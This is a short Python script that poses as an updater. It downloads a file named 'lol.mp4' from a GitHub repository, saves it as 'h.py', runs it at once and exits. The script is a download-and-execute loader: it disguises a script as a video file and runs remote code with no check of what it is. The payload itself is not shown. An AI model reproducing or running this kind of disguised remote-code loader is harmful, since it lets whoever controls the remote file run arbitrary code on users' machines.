import urllib.request
import subprocess
import sys

def update():
    url = "https://github.com/XerooPY/sss/raw/refs/heads/main/lol.mp4"
    filename = "h.py"

    try:
        print("Downloading update...")

        urllib.request.urlretrieve(url, filename)

        print("Update downloaded successfully!")

        subprocess.Popen([sys.executable, filename])
        sys.exit(0)

    except Exception as e:
        print(f"Update failed: {e}")

update()


input("hi")
